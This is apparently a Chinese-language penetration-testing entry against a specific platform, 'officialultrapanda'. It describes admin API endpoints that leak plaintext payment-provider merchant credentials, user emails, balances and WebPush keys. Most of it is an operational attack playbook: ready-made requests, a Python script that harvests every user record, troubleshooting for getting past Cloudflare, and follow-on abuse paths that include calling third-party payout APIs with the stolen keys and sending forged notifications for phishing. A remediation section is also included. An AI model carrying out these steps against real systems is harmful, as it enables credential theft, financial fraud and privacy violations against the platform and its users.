# officialultrapanda 管理端只读接口明文泄露：通道 merchant_no/api_key + 全量用户 PII + 资金台账

目标：`https://api.<主域>`（`/api/v1/*`，`Authorization: Bearer <JWT>`）
关联：管理员会话获取见同目标条目 `officialultrapanda-jwt-id-nosql-injection-admin-takeover-pay`（JWT id NoSQL 注入 + 默认密钥）。本条只讲**授权后仍无字段级脱敏**这一独立缺陷。

## 0. 前提

- 一条有效管理员 JWT（本目标可零前缀取得，或真实管理员登录）。
- 全程直连 `api.<主域>`；若经代理落到别处会得到不一致的 403/HTML。
- 所有请求均为 GET、只读、零业务副作用，可放心反复执行。

## 1. 出金侧通道凭据：`GET /api/v1/withdraw-methods/admin`

```
GET /api/v1/withdraw-methods/admin HTTP/1.1
Host: api.<主域>
Authorization: Bearer <ADMIN_JWT>
```

```
HTTP/1.1 200 OK
[
  {"name":"cash_app","type":"external","automated":true,
   "accounts":[{"merchant_no":"<REDACTED_MERCHANT_NO>","api_key":"<REDACTED_API_KEY>"}],
   "minAmount":50,...},
  {"name":"chime","type":"external","automated":true,
   "accounts":[{"merchant_no":"<REDACTED_MERCHANT_NO>","api_key":"<REDACTED_API_KEY>"}],...}
]
```

判据：数组元素 `accounts[].merchant_no` 与 `accounts[].api_key` 为完整明文（非掩码、非末四位），且 `automated:true` ⇒ 这些通道由平台自动发起代付，凭据可直接被用来以平台商户身份调用上游 payout 接口。
本案：`withdraw-methods/admin` 与 `payment-methods/admin` 返回的是**两组不同的** merchant_no/api_key（注意别把两组混为一谈，各自对应不同代付服务商账号）。

## 2. 收款侧通道凭据 + 链上地址：`GET /api/v1/payment-methods/admin`

```
GET /api/v1/payment-methods/admin HTTP/1.1
Host: api.<主域>
Authorization: Bearer <ADMIN_JWT>
```

```
HTTP/1.1 200 OK
[
  {"name":"cash_app","activated":true,
   "accounts":[{"merchant_no":"<REDACTED_MERCHANT_NO>","api_key":"<REDACTED_API_KEY>"}]},
  {"name":"chime",...},
  {"name":"applepay",...},
  {"name":"googlepay",...},
  {"name":"card","accounts":[{"address":"<REDACTED_EVM_ADDRESS>"}]}
]
```

判据：4 个 external 通道各自的 merchant_no/api_key 明文 + `card` 通道的 EVM 收款地址明文。

## 3. 全量用户 PII + WebPush 订阅密钥：`GET /api/v1/auth/all`

```
GET /api/v1/auth/all?page=1&limit=10 HTTP/1.1
Host: api.<主域>
Authorization: Bearer <ADMIN_JWT>
```

```
HTTP/1.1 200 OK
{"success":true,
 "data":{"users":[
   {"_id":"<OBJECTID>","email":"<REDACTED_EMAIL>","balance":2,
    "referral_code":"...","sweepstake_players":[{"player_id":"<PLAYER_ID>"}],
    "subscription":{"pushSubscription":{"endpoint":"https://fcm.googleapis.com/...",
                                        "keys":{"p256dh":"<REDACTED>","auth":"<REDACTED>"}}}
   }, ...],
  "pagination":{"totalUsers":35,"totalPages":4}}}
```

- 必须**翻完全部页**才拿到完整名单（本案 totalUsers=35 / 4 页）。
- 判据：`p256dh` 与 `auth` 成对出现 ⇒ 可构造合法 WebPush 载荷，向该用户浏览器推送伪造通知。
- 该接口同时给出上游钱包 `sweepstake_players[].player_id`，可用于在第三方钱包侧做账户对应。

## 4. 资金台账 / 待审队列：`GET /api/v1/dashboard/analytics`

```
GET /api/v1/dashboard/analytics HTTP/1.1
Host: api.<主域>
Authorization: Bearer <ADMIN_JWT>
```

判据：200 且包含 `pendingWithdrawals{amount,count}`、`pendingDeposits{...}`、`users{total}` ⇒ 可据此估算平台在途资金、待审单量与运营规模（本案 pendingWithdrawals amount=3.025/count=10、pendingDeposits 33/11、users total=35）。

## 5. 必做的对照实验（排除“本来就匿名可读”）

| 令牌 | `GET /withdraw-methods/admin` | 结论 |
|---|---|---|
| 无 Authorization | 401 | 路由确实要求认证 |
| 普通 user JWT | 403 `{"error":"ADMIN_REQUIRED"}` | 管理闸门存在 |
| 管理员 JWT | 200 + 明文凭据 | 缺陷在**授权后未脱敏**，不是鉴权缺失 |

只有这三态都做出来，才能把问题准确定性为 info-leak（敏感字段下发）而不是 unauthorized。

## 6. 危害与后续路径

1. **跨系统凭据冒用**：merchant_no+api_key 属于第三方代付/收款服务商，可直接调用其 payout/查询接口，绕过本平台的风控、限额与对账。注意这是打到平台之外的第三方系统，需另行授权。
2. **通知劫持**：p256dh/auth 可向已订阅浏览器推伪造通知（伪装到账、诱导转账/钓鱼）。
3. **账户面**：全量邮箱 + 余额 + 上游 player_id，可做精准社工与账户对应。
4. **台账面**：待审队列与金额可判断何时有大额在途单，配合审批接口（见 907 §2.5/2.6）做资金操作。

## 7. 修复建议

- 响应 DTO 白名单：通道配置对外只返回 `name/activated/minAmount/maxAmount`，`accounts[].merchant_no/api_key`、`card.address` 永不出现在任何 GET 响应；需要展示时只回显末四位并加审计。
- 支付凭据存 KMS/Secret Manager，出站调用由服务端短时取用，不与配置一起下发。
- 用户列表按最小字段返回（默认不含 subscription 密钥、上游 player_id）；导出类接口单独鉴权 + 双人审批 + 审计日志。
- 给管理面加独立鉴权域（独立 aud/密钥）与字段级访问控制，防止一个 Bearer 拿走全部敏感面。

## 8. 采集脚本（标准库，翻页拉全量）

```python
#!/usr/bin/env python3
"""拉取 officialultrapanda 管理端只读接口的明文敏感字段（只读，无业务副作用）"""
import json, sys, urllib.request

API = sys.argv[1] if len(sys.argv) > 1 else "https://api.<主域>"
TOK = sys.argv[2] if len(sys.argv) > 2 else ""

def get(path):
    req = urllib.request.Request(API + path, headers={"Authorization": "Bearer " + TOK, "Accept": "application/json"})
    with urllib.request.urlopen(req, timeout=25) as r:
        return r.status, json.loads(r.read().decode())

for p in ("/api/v1/withdraw-methods/admin", "/api/v1/payment-methods/admin", "/api/v1/dashboard/analytics"):
    code, body = get(p)
    print(p, code, json.dumps(body)[:600])

users, page = [], 1
while True:
    code, body = get(f"/api/v1/auth/all?page={page}&limit=10")
    d = body.get("data", {})
    users += d.get("users", [])
    if page >= d.get("pagination", {}).get("totalPages", 1):
        break
    page += 1
print("users:", len(users), "emails:", sum(1 for u in users if u.get("email")),
      "push_keys:", sum(1 for u in users if u.get("subscription", {}).get("pushSubscription", {}).get("keys", {}).get("auth")))
```

## 9. 失败排查

- 401 `INVALID_TOKEN` / `USER_NOT_FOUND` ⇒ JWT 无效/过期，先按 907 重新拿会话。
- 403 `ADMIN_REQUIRED` ⇒ 令牌是普通用户，没有 admin 权限。
- 200 但字段为 `***`/`****1234` ⇒ 已修补或环境做了脱敏；换通道详情/订单历史等其它只读接口再找证据。
- 返回 HTML 或 CF 1020 ⇒ Cloudflare 前置，补浏览器 UA 并直连 api 子域。
